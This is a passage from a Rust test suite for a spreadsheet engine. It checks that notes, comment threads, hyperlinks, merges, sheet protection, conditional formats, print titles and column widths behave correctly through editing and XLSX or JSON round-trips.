        warnings.iter().filter(|w| w.contains("was damaged")).collect::<Vec<_>>(),
        [&"The value saved in Sheet1!B5 (and 1 more) was damaged, so it was dropped; the cells with a formula calculate theirs again.".to_string()]
    );

    // Opened in the session, the formula calculates its value again.
    s.execute("file.open", json!({"name": "book.json", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(v(&s, "B5"), Value::Number(4.0));
    assert_eq!(v(&s, "C5"), Value::Empty);
}

#[test]
fn notes_comments_and_links_survive_a_json_save() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "note", "author": "Example"})).unwrap();
    s.execute("review.newComment", json!({"cell": "B2", "text": "comment", "author": "Example"})).unwrap();
    s.execute("insert.link", json!({"cell": "C3", "target": "Sheet1!A1", "tooltip": "jump"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let bytes = crate::io::save_bytes(wb, "book.json").unwrap();
    let (back, _) = crate::io::open_bytes("book.json", &bytes).unwrap();
    let (before, after) = (wb.active().unwrap(), back.active().unwrap());
    assert_eq!((before.comments.len(), before.hyperlinks.len()), (2, 1));
    assert_eq!(after.comments, before.comments);
    assert_eq!(after.hyperlinks, before.hyperlinks);
    assert_eq!(after.cells, before.cells);
}

/// Writing a note or a comment on a cell that has one of the same kind edits its text: the
/// replies, the resolved state, the dates and the note's box stay. `comment` replaced the whole
/// thread, so editing a comment dropped its replies.
#[test]
fn editing_a_note_or_a_comment_keeps_its_thread() {
    let mut s = s();
    s.execute("review.newComment", json!({"cell": "B2", "text": "first", "author": "Ada"})).unwrap();
    s.execute("review.replyComment", json!({"cell": "B2", "text": "reply", "author": "Bob"})).unwrap();
    s.execute("review.resolveComment", json!({"cell": "B2", "resolved": true})).unwrap();
    s.execute("review.newComment", json!({"cell": "B2", "text": "edited"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "note", "author": "Ada"})).unwrap();
    s.execute("review.showNote", json!({"cell": "A1"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "changed"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let thread = &sh.comments[&CellRef::parse("B2").unwrap()];
    assert_eq!((thread.author.as_str(), thread.text.as_str()), ("Ada", "edited"));
    assert_eq!(thread.replies, vec![("Bob".to_string(), "reply".to_string())]);
    assert!(thread.resolved && thread.threaded);
    let note = &sh.comments[&CellRef::parse("A1").unwrap()];
    assert_eq!((note.author.as_str(), note.text.as_str()), ("Ada", "changed"));
    assert!(note.visible && !note.threaded);
    // A note written over a comment replaces it.
    s.execute("review.newNote", json!({"cell": "B2", "text": "plain"})).unwrap();
    let d = s.doc().unwrap();
    let replaced = &d.wb.active().unwrap().comments[&CellRef::parse("B2").unwrap()];
    assert!(!replaced.threaded && replaced.replies.is_empty());
}

#[test]
fn deleting_the_primary_comment_keeps_earlier_threads_and_is_undoable() {
    let mut s = s();
    let cell = CellRef::parse("B2").unwrap();
    let note = CellRef::parse("B3").unwrap();
    s.execute("review.newComment", json!({"cell": "B2", "text": "primary"})).unwrap();
    s.execute("review.newNote", json!({"cell": "B3", "text": "ordinary note"})).unwrap();
    let first = gridcraft_model::CommentThread {
        uid: Default::default(),
        author: "Ada".into(),
        text: "first".into(),
        replies: vec![],
        resolved: false,
        dates: vec![],
    };
    let previous = gridcraft_model::CommentThread {
        uid: Default::default(),
        author: "Bob".into(),
        text: "previous".into(),
        replies: vec![("Cal".into(), "reply".into())],
        resolved: true,
        dates: vec!["2026-01-01T09:00:00Z".into(), "2026-01-01T10:00:00Z".into()],
    };
    let sheet = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sheet.comments.get_mut(&cell).unwrap().other_threads = vec![first.clone(), previous.clone()];
    let before = sheet.comments.clone();

    s.execute("review.deleteComment", json!({"cell": "B2", "primaryOnly": true})).unwrap();
    let after = &s.doc().unwrap().wb.active().unwrap().comments;
    let promoted = &after[&cell];
    assert_eq!(promoted.uid.get(), previous.uid.get());
    assert_eq!((promoted.author.as_str(), promoted.text.as_str()), ("Bob", "previous"));
    assert_eq!(promoted.replies, previous.replies);
    assert_eq!(promoted.dates, previous.dates);
    assert!(promoted.threaded && promoted.resolved);
    assert_eq!(promoted.other_threads, [first]);
    assert_eq!(after[&note], before[&note]);

    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().comments, before);
    s.execute("review.deleteComment", json!({"cell": "B3"})).unwrap();
    let after = &s.doc().unwrap().wb.active().unwrap().comments;
    assert!(!after.contains_key(&note));
    assert_eq!(after[&cell], before[&cell]);
}

#[test]
fn deleting_comments_on_the_selection_clears_all_threads_and_is_undoable() {
    let mut s = s();
    for at in ["B2", "B3", "C2"] {
        s.execute("review.newComment", json!({"cell": at, "text": "Primary"})).unwrap();
    }
    let cell = CellRef::parse("B2").unwrap();
    let outside = CellRef::parse("C2").unwrap();
    let sheet = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sheet.comments.get_mut(&cell).unwrap().other_threads.push(gridcraft_model::CommentThread {
        uid: Default::default(),
        author: "Ada".into(),
        text: "Earlier".into(),
        replies: vec![],
        resolved: false,
        dates: vec![],
    });
    let before = sheet.comments.clone();

    s.execute("selection.set", json!({"range": "B2:B3"})).unwrap();
    s.execute("review.deleteComment", json!({})).unwrap();
    let after = &s.doc().unwrap().wb.active().unwrap().comments;
    assert_eq!(after.len(), 1);
    assert_eq!(after[&outside], before[&outside]);

    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().comments, before);
}

/// A protected sheet locks its drawing objects, notes and comments included: adding, editing,
/// replying, resolving, deleting or toggling visibility on a protected sheet is refused without
/// changing the workbook or undo stack, while unprotected sheets remain editable.
#[test]
fn notes_respect_sheet_protection() {
    let mut s = s();
    s.execute("review.newNote", json!({"cell": "B1", "text": "Original", "author": "QA"})).unwrap();
    s.execute("review.newComment", json!({"cell": "C1", "text": "Thread", "author": "QA"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Open"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let undo_len = s.doc().unwrap().undo.len();
    assert!(s.execute("review.newNote", json!({"cell": "A1", "text": "New note", "author": "QA"})).is_err());
    assert!(s.execute("review.newNote", json!({"cell": "B1", "text": "Updated", "author": "QA"})).is_err());
    assert!(s.execute("review.newComment", json!({"cell": "A1", "text": "New comment"})).is_err());
    assert!(s.execute("review.newComment", json!({"cell": "C1", "text": "Edited"})).is_err());
    assert!(s.execute("review.replyComment", json!({"cell": "C1", "text": "Reply", "author": "QA"})).is_err());
    assert!(s.execute("review.resolveComment", json!({"cell": "C1", "resolved": true})).is_err());
    assert!(s.execute("review.deleteComment", json!({"cell": "B1"})).is_err());
    assert!(s.execute("review.deleteComment", json!({"cell": "C1"})).is_err());
    assert!(s.execute("review.showNote", json!({"cell": "B1"})).is_err());
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    assert_eq!(s.doc().unwrap().undo.len(), undo_len);
    let comments = &s.doc().unwrap().wb.active().unwrap().comments;
    assert_eq!(comments.len(), 2);
    let b1 = &comments[&CellRef::parse("B1").unwrap()];
    assert_eq!(b1.text, "Original");
    assert!(!b1.visible);
    let c1 = &comments[&CellRef::parse("C1").unwrap()];
    assert_eq!(c1.text, "Thread");
    assert!(c1.replies.is_empty());
    assert!(!c1.resolved);

    // Cross-sheet targeting of an unprotected sheet still works while sheet 0 is protected.
    s.execute("review.newNote", json!({"sheet": "Open", "cell": "A1", "text": "Allowed"})).unwrap();
    assert!(s.doc().unwrap().wb.sheet(1).unwrap().comments.contains_key(&CellRef::parse("A1").unwrap()));

    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("review.showNote", json!({"cell": "B1"})).unwrap();
    s.execute("review.replyComment", json!({"cell": "C1", "text": "Reply", "author": "QA"})).unwrap();
    s.execute("review.resolveComment", json!({"cell": "C1", "resolved": true})).unwrap();
    s.execute("review.deleteComment", json!({"cell": "B1"})).unwrap();
}

/// A cut moves the block's notes, hyperlinks and merged areas with it. The source's cells and
/// pictures were removed but the block's merges and notes were not, so one merged block became
/// two (an empty one left at the old place) and a note ended up on both the old and the new
/// cell. Hyperlinks were not transferred at all.
#[test]
fn a_cut_moves_the_sources_notes_hyperlinks_and_merges() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "y"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "note", "author": "Example"})).unwrap();
    s.execute("insert.link", json!({"cell": "A1", "target": "https://example.com"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "A1:B1"})).unwrap();

    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();

    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let (a1, d1) = (CellRef::parse("A1").unwrap(), CellRef::parse("D1").unwrap());
    assert_eq!(sh.merges, vec![gridcraft_core::RangeRef::parse("D1:E1").unwrap()], "the old merge must not stay behind");
    assert!(!sh.comments.contains_key(&a1), "the note moved");
    assert!(sh.comments.contains_key(&d1), "the note is at the new cell");
    assert!(!sh.hyperlinks.contains_key(&a1), "the hyperlink moved");
    assert!(sh.hyperlinks.contains_key(&d1), "the hyperlink is at the new cell");
    // The cells themselves moved as before; E1 is covered by the pasted merge (merging
    // A1:B1 cleared B1, so only the anchor's content travels).
    assert_eq!(v(&s, "D1"), Value::text("x"));
    assert!(v(&s, "A1").is_empty() && v(&s, "B1").is_empty());
}

/// A cell that holds only a hyperlink (its content cleared) is still part of the block: a
/// cut must carry the link to the destination instead of dropping it with the source.
#[test]
fn a_cut_carries_a_link_only_cell() {
    let mut s = s();
    s.execute("insert.link", json!({"cell": "A1", "target": "https://example.com"})).unwrap();
    let a1 = CellRef::parse("A1").unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.remove_cell(a1);
    assert!(sh.cell(a1).is_none(), "A1 holds only the link");
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();

    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert!(!sh.hyperlinks.contains_key(&CellRef::parse("A1").unwrap()), "the link left the source");
    assert!(sh.hyperlinks.contains_key(&CellRef::parse("D1").unwrap()), "the link arrived at the destination");
}

/// Page Layout ▸ Print Titles: naming one axis must not clear the other. `print_titles` read
/// both `rows` and `cols` into `Option`s and assigned both unconditionally, so
/// `{"rows":"2:2"}` silently dropped the repeated columns from every printed page.
#[test]
fn print_titles_keeps_the_axis_it_is_not_given() {
    let mut s = s();
    s.execute("pageLayout.printTitles", json!({"rows": "1:1", "cols": "A:A"})).unwrap();
    let titles = |s: &Session| {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        (sh.print.title_rows, sh.print.title_cols)
    };
    assert_eq!(titles(&s), (Some((0, 0)), Some((0, 0))));
    // Only rows: the columns stay.
    s.execute("pageLayout.printTitles", json!({"rows": "2:2"})).unwrap();
    assert_eq!(titles(&s), (Some((1, 1)), Some((0, 0))), "rows alone must not clear the columns");
    // Only columns: the rows stay.
    s.execute("pageLayout.printTitles", json!({"cols": "B:B"})).unwrap();
    assert_eq!(titles(&s), (Some((1, 1)), Some((1, 1))), "columns alone must not clear the rows");
    // An empty value clears that axis on purpose.
    s.execute("pageLayout.printTitles", json!({"cols": ""})).unwrap();
    assert_eq!(titles(&s), (Some((1, 1)), None));
    // A bad range is an error, not a silent wipe.
    assert!(s.execute("pageLayout.printTitles", json!({"rows": "not a range"})).is_err());
    assert_eq!(titles(&s), (Some((1, 1)), None));
}

/// Sorting and removing duplicates rewrite the rows of a range. The cells, pictures, row heights
/// and anchors travel with them, but the notes and hyperlinks hung off their old cells: a note
/// describing one record ended up annotating whatever landed on that row, and on a removed row it
/// annotated blank cells.
#[test]
fn sort_and_remove_duplicates_move_the_rows_notes_and_links() {
    fn setup(values: [&str; 5]) -> Session {
        let mut s = s();
        for (row, text) in values.iter().enumerate() {
            s.execute("cell.set", json!({"cell": format!("A{}", row + 1), "input": text})).unwrap();
        }
        s.execute("review.newNote", json!({"cell": "B5", "text": "late", "author": "Example"})).unwrap();
        s.execute("insert.link", json!({"cell": "B4", "target": "https://example.com/4"})).unwrap();
        s
    }
    let notes_and_links = |s: &Session| {
        let sh = s.doc().unwrap().wb.active().unwrap().clone();
        let cells = ["B2", "B3", "B4", "B5"].map(|c| CellRef::parse(c).unwrap());
        (cells.map(|c| sh.comments.get(&c).map(|m| m.text.clone())), cells.map(|c| sh.hyperlinks.get(&c).map(|h| h.target.clone())))
    };

    // Sort ascending with unique keys d,a,e,b,c: the order becomes a(2), b(4), c(5), d(1), e(3).
    // The note on B5 describes row 5's record ("c"), which lands on row 3; the link on B4
    // describes row 4's record ("b"), which lands on row 2. Both must travel with their record.
    let mut s = setup(["d", "a", "e", "b", "c"]);
    s.execute("data.sort", json!({"range": "A1:B5", "keys": [{"column": "A"}]})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text("c"));
    assert_eq!(v(&s, "A5"), Value::text("e"));
    let (notes, links) = notes_and_links(&s);
    assert_eq!(notes[1], Some("late".to_string()), "the note moved with its record: {notes:?}");
    assert_eq!(links[0], Some("https://example.com/4".to_string()), "the link moved with its record: {links:?}");

    // Remove duplicates keeps the first of each value: rows 3 and 5 go, and row 4's record moves
    // to row 3. The note on B5 described row 5 and goes with it.
    let mut s = setup(["a", "b", "a", "c", "a"]);
    s.execute("data.removeDuplicates", json!({"range": "A1:B5"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text("c"));
    let (notes, _) = notes_and_links(&s);
    assert!(notes.iter().all(Option::is_none), "a note on a removed row goes with it: {notes:?}");
}

/// Insert › Link sorts a target as Excel's dialog does: a sheet reference, a defined name or `#…` is
/// a place in this document, anything else an existing file or web page. A file saved as a
/// `location` opens nothing in Excel (#800).
#[test]
fn links_to_files_are_saved_as_external_relationships() {
    use std::io::Read;
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Price", "refersTo": "=Sheet1!$A$1"})).unwrap();
    s.execute("insert.table", json!({"range": "F1:G3", "name": "Sales"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Q#1"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    let links = [
        ("A1", "Source.xlsx", true),
        ("A2", r"C:\Temp\Book.xlsx", true),
        ("A3", r"..\Reports\Q1.xlsx", true),
        ("A4", "Other.xlsx#Sheet1!A2", true),
        ("A5", "https://example.com/a.xlsx", true),
        ("A6", "Sheet1!B2", false),
        ("A7", "#Sheet1!B3", false),
        ("A8", "Price", false),
        ("A9", "'Sheet1'!C4:D5", false),
        ("A10", "Sales", false),
        ("A11", "'Q#1'!B2", false),
    ];
    for (cell, target, _) in links {
        s.execute("insert.link", json!({"cell": cell, "target": target})).unwrap();
    }
    let bytes = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes.clone())).unwrap();
    let mut part = |name: &str| {
        let mut text = String::new();
        zip.by_name(name).unwrap().read_to_string(&mut text).unwrap();
        text
    };
    let (sheet, rels) = (part("xl/worksheets/sheet1.xml"), part("xl/worksheets/_rels/sheet1.xml.rels"));
    for (cell, target, external) in links {
        let file = target.split_once('#').map_or(target, |(f, _)| f);
        let as_rel = format!("Target=\"{file}\" TargetMode=\"External\"");
        let as_location = format!("location=\"{}\"", target.trim_start_matches('#'));
        assert_eq!(rels.contains(&as_rel), external, "{cell} {target}: {rels}");
        assert_eq!(sheet.contains(&as_location), !external, "{cell} {target}: {sheet}");
    }
    assert!(sheet.contains("location=\"Sheet1!A2\""), "{sheet}");
    let (back, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    for (cell, target, external) in links {
        let h = &back.sheet(0).unwrap().hyperlinks[&CellRef::parse(cell).unwrap()];
        assert_eq!((h.target.as_str(), h.external), (target.trim_start_matches('#'), external), "{cell}");
    }
}

#[test]
fn evaluate_formula_steps_snap_only_the_root() {
    // Excel snaps a near-cancelling subtraction only at the root of a formula, so an inner step shows
    // the IEEE residue while the final result of =(A1-B1) is the same residue, and =A1-B1 shows 0 for both.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1.0, 1.0 + f64::EPSILON]]})).unwrap();
    let steps = |s: &mut Session, f: &str| s.execute("formulas.evaluateFormula", json!({"formula": f})).unwrap();
    let find = |r: &serde_json::Value, expr: &str| {
        r["steps"].as_array().unwrap().iter().find(|x| x["expression"] == expr).map(|x| x["value"].as_f64().unwrap())
    };

    let r = steps(&mut s, "=(A1-B1)");
    assert_eq!(find(&r, "A1-B1"), Some(-f64::EPSILON));
    assert_eq!(r["result"].as_f64(), Some(-f64::EPSILON));

    let r = steps(&mut s, "=A1-B1");
    assert_eq!(find(&r, "A1-B1"), Some(0.0), "the root step is the result");
    assert_eq!(r["result"].as_f64(), Some(0.0));

    // An inner step of a larger formula does not snap, even when it is itself a subtraction.
    let r = steps(&mut s, "=A1-B1+0");
    assert_eq!(find(&r, "A1-B1"), Some(-f64::EPSILON));
    assert_eq!(r["result"].as_f64(), Some(-f64::EPSILON));
}

#[test]
fn vertical_alignment_commands_and_roundtrip() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "top"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "middle"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "bottom"})).unwrap();

    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("home.alignTop", json!({})).unwrap();

    s.execute("selection.set", json!({"range": "A2"})).unwrap();
    s.execute("home.alignMiddle", json!({})).unwrap();

    s.execute("selection.set", json!({"range": "A3"})).unwrap();
    s.execute("home.alignBottom", json!({})).unwrap();

    let style_of = |s: &Session, cell: &str| {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(cell).unwrap())).clone()
    };

    assert_eq!(style_of(&s, "A1").align.v, gridcraft_model::VAlign::Top);
    assert_eq!(style_of(&s, "A2").align.v, gridcraft_model::VAlign::Center);
    assert_eq!(style_of(&s, "A3").align.v, gridcraft_model::VAlign::Bottom);

    let d = s.doc().unwrap();
    let bytes = gridcraft_xlsx::write_xlsx(&d.wb).unwrap();
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let reopen_style = |cell: &str| reopened.styles.get(reopened.active().unwrap().style_id(CellRef::parse(cell).unwrap())).clone();
    assert_eq!(reopen_style("A1").align.v, gridcraft_model::VAlign::Top);
    assert_eq!(reopen_style("A2").align.v, gridcraft_model::VAlign::Center);
    assert_eq!(reopen_style("A3").align.v, gridcraft_model::VAlign::Bottom);
}

/// Icon-set thresholds as read from a file (one per icon, the first the lower bound) decide the
/// icon; a rule without thresholds uses Excel's defaults (percent 33 and 67) (#235).
#[test]
fn icon_set_thresholds_from_files_pick_the_icon() {
    use gridcraft_model::{CfRule, CfValueKind, CondFormat};
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[0], [10], [20], [30], [100]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "A1:A5", "rule": {"type": "iconSet", "set": "3Arrows"}})).unwrap();
    let icon = |s: &Session, a: &str| {
        let wb = &s.doc().unwrap().wb;
        crate::cf::CfCache::new().look(wb, 0, CellRef::parse(a).unwrap()).and_then(|l| l.icon).map(|(_, i)| i)
    };
    // Defaults: percent of the 0..100 span, so 30 is still the lowest icon.
    assert_eq!([icon(&s, "A1"), icon(&s, "A4"), icon(&s, "A5")], [Some(0), Some(0), Some(2)]);
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.cond_formats = vec![CondFormat {
        ranges: vec![gridcraft_core::RangeRef::parse("A1:A5").unwrap()],
        rule: CfRule::IconSet {
            set: "3Arrows".into(),
            thresholds: vec![CfValueKind::Percent(0.0), CfValueKind::Number(10.0), CfValueKind::Number(25.0)],
            reverse: false,
            show_value: true,
        },
        priority: 1,
        stop_if_true: false,
    }];
    assert_eq!([icon(&s, "A1"), icon(&s, "A2"), icon(&s, "A3"), icon(&s, "A4")], [Some(0), Some(1), Some(1), Some(2)]);
}

/// `home.conditionalFormat` styles take colours the way the other formatting commands do, refuse
/// keys they would drop, and keep a text criterion already written as a string literal.
#[test]
fn conditional_format_styles_take_hex_colours_and_quoted_values() {
    use gridcraft_model::{CfRule, Color, Fill, PatternType};
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Open"], ["Closed"], ["Blocked"]]})).unwrap();
    let rule = |s: &Session, i: usize| s.doc().unwrap().wb.active().unwrap().cond_formats[i].rule.clone();
    let style = |r: &CfRule| match r {
        CfRule::Expression { style, .. } | CfRule::CellIs { style, .. } => (**style).clone(),
        other => panic!("{other:?}"),
    };
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A1:A3", "rule": {"type": "expression", "formula": "=A1=\"Open\"", "style": {"fill": "#FFF2CC", "font": {"bold": true, "color": "#9C0006"}}}}),
    )
    .unwrap();
    let st = style(&rule(&s, 0));
    assert_eq!(st.fill, Fill::solid(Color::Rgb(0xFFF2CC)));
    assert_eq!((st.font.bold, st.font.color), (true, Color::Rgb(0x9C0006)));
    // A fill colour without a pattern is solid; the model's own shape still works.
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": {"fill": {"fg": "C6EFCE"}}}}),
    )
    .unwrap();
    assert_eq!(style(&rule(&s, 0)).fill, Fill { pattern: PatternType::Solid, fg: Color::Rgb(0xC6EFCE), bg: Color::Auto });
    let internal = json!({"fill": {"pattern": "Solid", "fg": {"Rgb": 16773836}}, "borders": {"left": {"style": "Thin", "color": "#C00000"}}});
    s.execute("home.conditionalFormat", json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": internal}})).unwrap();
    let st = style(&rule(&s, 0));
    assert_eq!((st.fill.fg, st.borders.left.color), (Color::Rgb(0xFFF2CC), Color::Rgb(0xC00000)));
    // `"none"` is no fill (the format only sets the font), as `home.fillColor` reads it.
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": {"fill": "none", "font": {"bold": true}}}}),
    )
    .unwrap();
    let st = style(&rule(&s, 0));
    assert_eq!((st.fill, st.font.bold), (Fill::default(), true));
    // Keys that would be dropped, leaving a rule that shows nothing, are refused.
    let n = s.doc().unwrap().wb.active().unwrap().cond_formats.len();
    for bad in [json!({"preset": "greenFill"}), json!({"fillColor": "#FFF2CC"}), json!({"fill": "#nothex"}), json!("bold")] {
        let e = s.execute("home.conditionalFormat", json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": bad}}));
        assert!(e.is_err(), "{bad} should be refused");
    }
    assert_eq!(s.doc().unwrap().wb.active().unwrap().cond_formats.len(), n);

    // `"Closed"` (a string literal, as in the file) and `Closed` both match the text Closed.
    for value in ["\"Closed\"", "Closed"] {
        s.execute(
            "home.conditionalFormat",
            json!({"range": "A1:A3", "rule": {"type": "cellIs", "operator": "equal", "value": value, "preset": "greenFill"}}),
        )
        .unwrap();
        assert!(matches!(rule(&s, 0), CfRule::CellIs { ref a, .. } if a == "\"Closed\""), "{value}");
        let wb = s.doc().unwrap().wb.clone();
        let mut cache = crate::cf::CfCache::new();
        let mut fill = |c: &str| cache.look(&wb, 0, CellRef::parse(c).unwrap()).and_then(|l| l.style).map(|st| st.fill.fg);
        assert_eq!(fill("A2"), Some(Color::Rgb(0xC6EFCE)), "{value}");
        s.execute("edit.undo", json!({})).unwrap();
    }
    // Text with quotes inside that isn't one literal is still quoted as text.
    s.execute("home.conditionalFormat", json!({"range": "A1", "rule": {"type": "cellIs", "operator": "equal", "value": "say \"hi\""}})).unwrap();
    assert!(matches!(rule(&s, 0), CfRule::CellIs { ref a, .. } if a == "\"say \"\"hi\"\"\""));
}

#[test]
fn row_height_and_column_width_take_a_list_of_areas() {
    // Issue #341: header drags on a multi-area selection size every selected line in one step.
    let mut s = s();
    s.execute("home.columnWidth", json!({"cols": "B:B,D:E", "width": 120})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "2:2,4:5", "height": 40})).unwrap();
    let widths: Vec<f32> = (0..6).map(|c| s.doc().unwrap().wb.active().unwrap().col_width(c)).collect();
    let heights: Vec<f32> = (0..6).map(|r| s.doc().unwrap().wb.active().unwrap().row_height(r)).collect();
    for c in [1, 3, 4] {
        assert_eq!(widths[c], 120.0, "column {c}");
    }
    for c in [0, 2, 5] {
        assert_ne!(widths[c], 120.0, "column {c}");
    }
    for r in [1, 3, 4] {
        assert_eq!(heights[r], 40.0, "row {r}");
    }
    for r in [0, 2, 5] {
        assert_ne!(heights[r], 40.0, "row {r}");
    }
    assert!(s.execute("home.columnWidth", json!({"cols": "B:B,nope", "width": 50})).is_err());
    assert_eq!(s.doc().unwrap().wb.active().unwrap().col_width(1), 120.0, "a bad list changes nothing");
}

/// Programmatic callers lay out a sheet that isn't the active one: `sheet` (or a `Sheet!` prefix on
/// `rows`, `cols` or `cell`) picks it, instead of being ignored in favour of the active sheet.
#[test]
fn line_sizes_and_freeze_panes_take_a_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Data"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let sheet = |s: &Session, i: usize| s.doc().unwrap().wb.sheets[i].clone();
    let before = sheet(&s, 0);

    s.execute("view.freezePanes", json!({"sheet": "Data", "cell": "A2"})).unwrap();
    s.execute("home.columnWidth", json!({"sheet": "Data", "cols": "A:A", "width": 150})).unwrap();
    s.execute("home.columnWidth", json!({"cols": "Data!B:B,D:D", "chars": 20})).unwrap();
    // A null `sheet` is no `sheet`, as everywhere else: the prefix decides.
    s.execute("home.columnWidth", json!({"sheet": null, "cols": "Data!C:C", "chars": 20})).unwrap();
    s.execute("home.rowHeight", json!({"sheet": 1, "rows": "1:1", "height": 40})).unwrap();
    s.execute("home.hideColumns", json!({"sheet": "Data", "cols": "E:E"})).unwrap();
    s.execute("home.defaultWidth", json!({"sheet": "Data", "width": 80})).unwrap();
    let data = sheet(&s, 1);
    assert_eq!(data.freeze, Some((1, 0)));
    assert_eq!((data.col_width(0), data.col_width(1), data.col_width(2), data.col_width(3)), (150.0, 145.0, 145.0, 145.0));
    assert_eq!(data.row_height(0), 40.0);
    assert!(data.cols.get(&4).is_some_and(|c| c.hidden));
    assert_eq!(data.default_col_width, 80.0);
    assert_eq!(sheet(&s, 0), before, "the active sheet is untouched");
    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0);

    s.execute("view.freezePanes", json!({"cell": "Data!B3"})).unwrap();
    assert_eq!(sheet(&s, 1).freeze, Some((2, 1)));
    s.execute("view.unfreezePanes", json!({"sheet": "Data"})).unwrap();
    s.execute("view.freezeTopRow", json!({"sheet": "Data"})).unwrap();
    assert_eq!(sheet(&s, 1).freeze, Some((1, 0)));

    // The selection belongs to the active sheet: another sheet needs explicit lines or a cell, and
    // a prefix can't contradict `sheet`.
    assert!(s.execute("home.columnWidth", json!({"sheet": "Data", "width": 10})).is_err());
    s.execute("view.unfreezePanes", json!({"sheet": "Data"})).unwrap();
    assert!(s.execute("view.freezePanes", json!({"sheet": "Data"})).is_err());
    assert!(s.execute("home.columnWidth", json!({"sheet": "Sheet1", "cols": "Data!B:B", "width": 10})).is_err());
    assert!(s.execute("home.rowHeight", json!({"rows": "Nope!1:1", "height": 10})).is_err());
    assert_eq!(sheet(&s, 0), before);
}

#[test]
fn xlsx_roundtrip_keeps_unedited_column_widths_and_writes_resizes() {
    use std::io::{Cursor, Read, Write};

    let worksheet = r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
        <sheetFormatPr defaultRowHeight="15" defaultColWidth="9"/>
        <cols>
            <col min="1" max="6" width="8.36328125" customWidth="1"/>
            <col min="7" max="7" width="9.26953125" customWidth="1"/>
            <col min="8" max="8" width="8.3671875" customWidth="1"/>
            <col min="9" max="9" width="8.36328125" customWidth="1"/>
        </cols>
        <sheetData><row r="1"><c r="A1"><v>42</v></c></row></sheetData>
    </worksheet>"#;
    const SHEET: &str = "xl/worksheets/sheet1.xml";
    let seed = gridcraft_xlsx::write_xlsx(&gridcraft_model::Workbook::new()).unwrap();
    let mut originals = zip::ZipArchive::new(Cursor::new(seed)).unwrap();
    let mut package = zip::ZipWriter::new(Cursor::new(Vec::new()));
    for index in 0..originals.len() {
        let mut part = originals.by_index(index).unwrap();
        let name = part.name().unwrap().into_owned();
        package.start_file(name.as_str(), zip::write::SimpleFileOptions::default()).unwrap();
        if name == SHEET {
            package.write_all(worksheet.as_bytes()).unwrap();
        } else {
            std::io::copy(&mut part, &mut package).unwrap();
        }
    }
    let input = package.finish().unwrap().into_inner();
    let mut s = s();
    s.execute("file.open", json!({"name": "widths.xlsx", "base64": crate::io::base64_encode(&input)})).unwrap();

    let saved_sheet = |s: &mut Session| {
        let saved = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
        let bytes = crate::io::base64_decode(saved["base64"].as_str().unwrap()).unwrap();
